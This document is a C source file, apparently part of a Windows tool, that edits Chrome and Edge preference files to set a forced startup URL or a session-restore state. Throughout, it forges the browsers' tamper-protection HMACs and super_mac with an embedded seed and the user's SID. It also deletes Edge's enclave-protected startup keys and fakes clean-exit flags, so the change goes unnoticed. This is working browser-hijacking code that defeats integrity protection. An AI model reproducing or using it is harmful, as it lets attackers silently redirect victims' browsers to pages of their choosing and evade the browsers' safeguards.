#include "prefs_startup.h"
#include "utils.h"
#include "hmac_utils.h"
#include "json.h"
#include "prefs_io.h"
#include "edge_enclave.h"

static const unsigned char CHROME_SEED[64] = {
    0xe7, 0x48, 0xf3, 0x36, 0xd8, 0x5e, 0xa5, 0xf9, 0xdc, 0xdf, 0x25, 0xd8, 0xf3, 0x47, 0xa6, 0x5b,
    0x4c, 0xdf, 0x66, 0x76, 0x00, 0xf0, 0x2d, 0xf6, 0x72, 0x4a, 0x2a, 0xf1, 0x8a, 0x21, 0x2d, 0x26,
    0xb7, 0x88, 0xa2, 0x50, 0x86, 0x91, 0x0c, 0xf3, 0xa9, 0x03, 0x13, 0x69, 0x68, 0x71, 0xf3, 0xdc,
    0x05, 0x82, 0x37, 0x30, 0xc9, 0x1d, 0xf8, 0xba, 0x5c, 0x4f, 0xd9, 0xc8, 0x84, 0xb5, 0x05, 0xa8
};

static void get_seed(const WCHAR* browser, const unsigned char** seed, SIZE_T* seedLen) {
    if (WStrCmpI(browser, L"chrome") == 0) {
        *seed = CHROME_SEED;
        *seedLen = 64;
        return;
    }
    static unsigned char empty = 0;
    *seed = &empty;
    *seedLen = 0;
}

static JsonValue* ensure_object(JsonValue* parent, const char* key) {
    JsonValue* obj = JsonObjectGet(parent, key);
    if (!obj) {
        obj = JsonNewObject();
        JsonObjectSet(parent, key, obj);
    }
    return obj;
}

static void set_exit_type_normal(JsonValue* root) {
    JsonValue* profile = ensure_object(root, "profile");
    JsonObjectSet(profile, "exit_type", JsonNewString("Normal"));
}

static void strip_edge_ess_session(JsonValue* sess) {
    static const char* keys[] = {
        "restore_on_startup_edge_enclave",
        "restore_on_startup_edge_enclave_verify",
        "startup_urls_edge_enclave",
        "startup_urls_edge_enclave_verify",
        "restore_on_startup_edge_lightweight",
        "restore_on_startup_edge_lightweight_verify",
        "startup_urls_edge_lightweight",
        "startup_urls_edge_lightweight_verify",
        nullptr,
    };
    for (int i = 0; keys[i]; i++)
        JsonObjectDelete(sess, keys[i]);
}

static BOOL is_secure_prefs_path(const WCHAR* path) {
    return path && WStrStrI(path, L"Secure Preferences");
}

static BOOL patch_startup_to_file(const WCHAR* prefFile, const WCHAR* sid, const char* url,
                                  const WCHAR* browser) {
    if (!prefFile || !sid || !url || !url[0] || !browser) return FALSE;

    char* text = nullptr;
    if (!PrefsReadUtf8(browser, prefFile, &text, nullptr)) return FALSE;

    JsonValue* data = JsonParse(text);
    HeapFreeBytes(text);
    if (!data) return FALSE;

    JsonValue* sess = ensure_object(data, "session");
    JsonValue* ros = JsonNewNumber("4");
    JsonObjectSet(sess, "restore_on_startup", ros);
    JsonValue* urlsArr = JsonNewArray();
    JsonArrayPush(urlsArr, JsonNewString(url));
    JsonObjectSet(sess, "startup_urls", urlsArr);

    if (WStrCmpI(browser, L"msedge") == 0 && !is_secure_prefs_path(prefFile))
        strip_edge_ess_session(sess);

    set_exit_type_normal(data);

    JsonValue* profile = ensure_object(data, "profile");
    JsonObjectSet(profile, "exited_cleanly", JsonNewBool(1));

    JsonValue* bg = ensure_object(data, "background_mode");
    JsonObjectSet(bg, "enabled", JsonNewBool(0));

    const unsigned char* seed = nullptr;
    SIZE_T seedLen = 0;
    get_seed(browser, &seed, &seedLen);

    WCHAR* sidTrim = TrimSidForHmac(sid);
    char* sidTrimUtf8 = WideToUtf8(sidTrim);
    char* sidFullUtf8 = WideToUtf8(sid);
    HeapFreeBytes(sidTrim);

    char* rosMac = CalculateHMAC(ros, "session.restore_on_startup", sidTrimUtf8, seed, seedLen);
    char* urlsMac = CalculateHMAC(urlsArr, "session.startup_urls", sidTrimUtf8, seed, seedLen);

    JsonValue* protection = ensure_object(data, "protection");
    JsonValue* macs = ensure_object(protection, "macs");
    JsonValue* sessionMacs = ensure_object(macs, "session");
    JsonObjectSet(sessionMacs, "restore_on_startup", JsonNewString(rosMac));
    JsonObjectSet(sessionMacs, "startup_urls", JsonNewString(urlsMac));
    HeapFreeBytes(rosMac);
    HeapFreeBytes(urlsMac);
    JsonObjectDelete(sessionMacs, "restore_on_startup_encrypted_hash");
    JsonObjectDelete(sessionMacs, "startup_urls_encrypted_hash");

    char* serialized = JsonSerialize(data, 1);
    if (!serialized) {
        HeapFreeBytes(sidTrimUtf8);
        HeapFreeBytes(sidFullUtf8);
        JsonFree(data);
        return FALSE;
    }
    if (!PrefsWriteUtf8(browser, prefFile, serialized)) {
        HeapFreeBytes(serialized);
        HeapFreeBytes(sidTrimUtf8);
        HeapFreeBytes(sidFullUtf8);
        JsonFree(data);
        return FALSE;
    }
    HeapFreeBytes(serialized);

    char* super = CalcSuperMac(prefFile, sidTrimUtf8, seed, seedLen, browser);
    if (!super) super = CalcSuperMacFromMacs(macs, sidTrimUtf8, seed, seedLen);
    if (super) {
        JsonObjectSet(protection, "super_mac", JsonNewString(super));
        HeapFreeBytes(super);
        serialized = JsonSerialize(data, 1);
        if (serialized) {
            PrefsWriteUtf8(browser, prefFile, serialized);
            HeapFreeBytes(serialized);
        }
    }

    HeapFreeBytes(sidTrimUtf8);
    HeapFreeBytes(sidFullUtf8);
    JsonFree(data);
    return TRUE;
}

static BOOL patch_session_crashed_to_file(const WCHAR* prefFile, const WCHAR* sid,
                                          const WCHAR* browser) {
    if (!prefFile || !sid || !browser) return FALSE;

    char* text = nullptr;
    if (!PrefsReadUtf8(browser, prefFile, &text, nullptr)) return FALSE;

    JsonValue* data = JsonParse(text);
    HeapFreeBytes(text);
    if (!data) return FALSE;

    JsonValue* sess = ensure_object(data, "session");
    JsonValue* ros = JsonNewNumber("1");
    JsonObjectSet(sess, "restore_on_startup", ros);
    JsonObjectSet(sess, "startup_urls", JsonNewArray());

    if (WStrCmpI(browser, L"msedge") == 0 && !is_secure_prefs_path(prefFile))
        strip_edge_ess_session(sess);

    JsonValue* profile = ensure_object(data, "profile");
    JsonObjectSet(profile, "exit_type", JsonNewString("Crashed"));
    JsonObjectSet(profile, "exited_cleanly", JsonNewBool(0));

    JsonValue* sessions = ensure_object(data, "sessions");
    JsonObjectSet(sessions, "session_data_status", JsonNewNumber("1"));

    const unsigned char* seed = nullptr;
    SIZE_T seedLen = 0;
    get_seed(browser, &seed, &seedLen);

    WCHAR* sidTrim = TrimSidForHmac(sid);
    char* sidTrimUtf8 = WideToUtf8(sidTrim);
    char* sidFullUtf8 = WideToUtf8(sid);
    HeapFreeBytes(sidTrim);

    char* rosMac = CalculateHMAC(ros, "session.restore_on_startup", sidTrimUtf8, seed, seedLen);
    JsonValue* emptyUrls = JsonObjectGet(sess, "startup_urls");
    char* urlsMac = CalculateHMAC(emptyUrls, "session.startup_urls", sidTrimUtf8, seed, seedLen);

    JsonValue* protection = ensure_object(data, "protection");
    JsonValue* macs = ensure_object(protection, "macs");
    JsonValue* sessionMacs = ensure_object(macs, "session");
    JsonObjectSet(sessionMacs, "restore_on_startup", JsonNewString(rosMac));
    JsonObjectSet(sessionMacs, "startup_urls", JsonNewString(urlsMac));
    HeapFreeBytes(rosMac);
    HeapFreeBytes(urlsMac);

    char* serialized = JsonSerialize(data, 1);
    if (!serialized) {
        HeapFreeBytes(sidTrimUtf8);
        HeapFreeBytes(sidFullUtf8);
        JsonFree(data);
        return FALSE;
    }
    if (!PrefsWriteUtf8(browser, prefFile, serialized)) {
        HeapFreeBytes(serialized);
        HeapFreeBytes(sidTrimUtf8);
        HeapFreeBytes(sidFullUtf8);
        JsonFree(data);
        return FALSE;
    }
    HeapFreeBytes(serialized);

    char* super = CalcSuperMac(prefFile, sidTrimUtf8, seed, seedLen, browser);
    if (!super) super = CalcSuperMacFromMacs(macs, sidTrimUtf8, seed, seedLen);
    if (super) {
        JsonObjectSet(protection, "super_mac", JsonNewString(super));
        HeapFreeBytes(super);
        serialized = JsonSerialize(data, 1);
        if (serialized) {
            PrefsWriteUtf8(browser, prefFile, serialized);
            HeapFreeBytes(serialized);
        }
    }

    HeapFreeBytes(sidTrimUtf8);
    HeapFreeBytes(sidFullUtf8);
    JsonFree(data);
    return TRUE;
}

BOOL PrefsPatchSessionCrashedRestore(const WCHAR* sid, const WCHAR* profilePath,
                                     const WCHAR* browser) {
    if (!sid || !sid[0] || !profilePath || !profilePath[0] || !browser) return FALSE;

    WCHAR* secure = nullptr;
    WCHAR* prefs = nullptr;
    if (!GetPrefsPaths(profilePath, &secure, &prefs)) return FALSE;

    BOOL haveSecure = PrefsFileExists(browser, secure);
    BOOL havePrefs = PrefsFileExists(browser, prefs);
    if (!haveSecure || !havePrefs) {
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return FALSE;
    }

    BOOL okSecure = patch_session_crashed_to_file(secure, sid, browser);
    BOOL okPrefs = patch_session_crashed_to_file(prefs, sid, browser);

    HeapFreeBytes(secure);
    HeapFreeBytes(prefs);
    return okSecure && okPrefs;
}

static BOOL patch_session_normal_to_file(const WCHAR* prefFile, const WCHAR* sid,
                                         const WCHAR* browser) {
    if (!prefFile || !sid || !browser) return FALSE;

    char* text = nullptr;
    if (!PrefsReadUtf8(browser, prefFile, &text, nullptr)) return FALSE;

    JsonValue* data = JsonParse(text);
    HeapFreeBytes(text);
    if (!data) return FALSE;

    JsonValue* sess = ensure_object(data, "session");
    JsonValue* ros = JsonNewNumber("5");
    JsonObjectSet(sess, "restore_on_startup", ros);
    JsonObjectSet(sess, "startup_urls", JsonNewArray());

    if (WStrCmpI(browser, L"msedge") == 0 && !is_secure_prefs_path(prefFile))
        strip_edge_ess_session(sess);

    JsonValue* profile = ensure_object(data, "profile");
    JsonObjectSet(profile, "exit_type", JsonNewString("Normal"));
    JsonObjectSet(profile, "exited_cleanly", JsonNewBool(1));

    JsonValue* sessions = ensure_object(data, "sessions");
    JsonObjectSet(sessions, "session_data_status", JsonNewNumber("0"));

    const unsigned char* seed = nullptr;
    SIZE_T seedLen = 0;
    get_seed(browser, &seed, &seedLen);

    WCHAR* sidTrim = TrimSidForHmac(sid);
    char* sidTrimUtf8 = WideToUtf8(sidTrim);
    char* sidFullUtf8 = WideToUtf8(sid);
    HeapFreeBytes(sidTrim);

    char* rosMac = CalculateHMAC(ros, "session.restore_on_startup", sidTrimUtf8, seed, seedLen);
    JsonValue* emptyUrls = JsonObjectGet(sess, "startup_urls");
    char* urlsMac = CalculateHMAC(emptyUrls, "session.startup_urls", sidTrimUtf8, seed, seedLen);

    JsonValue* protection = ensure_object(data, "protection");
    JsonValue* macs = ensure_object(protection, "macs");
    JsonValue* sessionMacs = ensure_object(macs, "session");
    JsonObjectSet(sessionMacs, "restore_on_startup", JsonNewString(rosMac));
    JsonObjectSet(sessionMacs, "startup_urls", JsonNewString(urlsMac));
    HeapFreeBytes(rosMac);
    HeapFreeBytes(urlsMac);

    char* serialized = JsonSerialize(data, 1);
    if (!serialized) {
        HeapFreeBytes(sidTrimUtf8);
        HeapFreeBytes(sidFullUtf8);
        JsonFree(data);
        return FALSE;
    }
    if (!PrefsWriteUtf8(browser, prefFile, serialized)) {
        HeapFreeBytes(serialized);
        HeapFreeBytes(sidTrimUtf8);
        HeapFreeBytes(sidFullUtf8);
        JsonFree(data);
        return FALSE;
    }
    HeapFreeBytes(serialized);

    char* super = CalcSuperMac(prefFile, sidTrimUtf8, seed, seedLen, browser);
    if (!super) super = CalcSuperMacFromMacs(macs, sidTrimUtf8, seed, seedLen);
    if (super) {
        JsonObjectSet(protection, "super_mac", JsonNewString(super));
        HeapFreeBytes(super);
        serialized = JsonSerialize(data, 1);
        if (serialized) {
            PrefsWriteUtf8(browser, prefFile, serialized);
            HeapFreeBytes(serialized);
        }
    }

    HeapFreeBytes(sidTrimUtf8);
    HeapFreeBytes(sidFullUtf8);
    JsonFree(data);
    return TRUE;
}

BOOL PrefsPatchSessionNormalLaunch(const WCHAR* sid, const WCHAR* profilePath,
                                   const WCHAR* browser) {
    if (!sid || !sid[0] || !profilePath || !profilePath[0] || !browser) return FALSE;

    WCHAR* secure = nullptr;
    WCHAR* prefs = nullptr;
    if (!GetPrefsPaths(profilePath, &secure, &prefs)) return FALSE;

    BOOL haveSecure = PrefsFileExists(browser, secure);
    BOOL havePrefs = PrefsFileExists(browser, prefs);
    if (!haveSecure || !havePrefs) {
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return FALSE;
    }

    BOOL okSecure = patch_session_normal_to_file(secure, sid, browser);
    BOOL okPrefs = patch_session_normal_to_file(prefs, sid, browser);

    HeapFreeBytes(secure);
    HeapFreeBytes(prefs);
    return okSecure && okPrefs;
}

BOOL PrefsPatchC01Startup(const WCHAR* sid, const WCHAR* profilePath, const WCHAR* browser,
                          const char* url) {
    if (!sid || !sid[0] || !profilePath || !profilePath[0] || !browser || !url || !url[0])
        return FALSE;

    WCHAR* secure = nullptr;
    WCHAR* prefs = nullptr;
    if (!GetPrefsPaths(profilePath, &secure, &prefs)) return FALSE;

    BOOL haveSecure = PrefsFileExists(browser, secure);
    BOOL havePrefs = PrefsFileExists(browser, prefs);
    if (!haveSecure || !havePrefs) {
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return FALSE;
    }

    BOOL okSecure = patch_startup_to_file(secure, sid, url, browser);
    BOOL okPrefs = patch_startup_to_file(prefs, sid, url, browser);

    HeapFreeBytes(secure);
    HeapFreeBytes(prefs);
    if (okSecure && okPrefs && WStrCmpI(browser, L"msedge") == 0)
        EdgeEnclavePatchStartup(sid, profilePath, url);
    return okSecure && okPrefs;
}
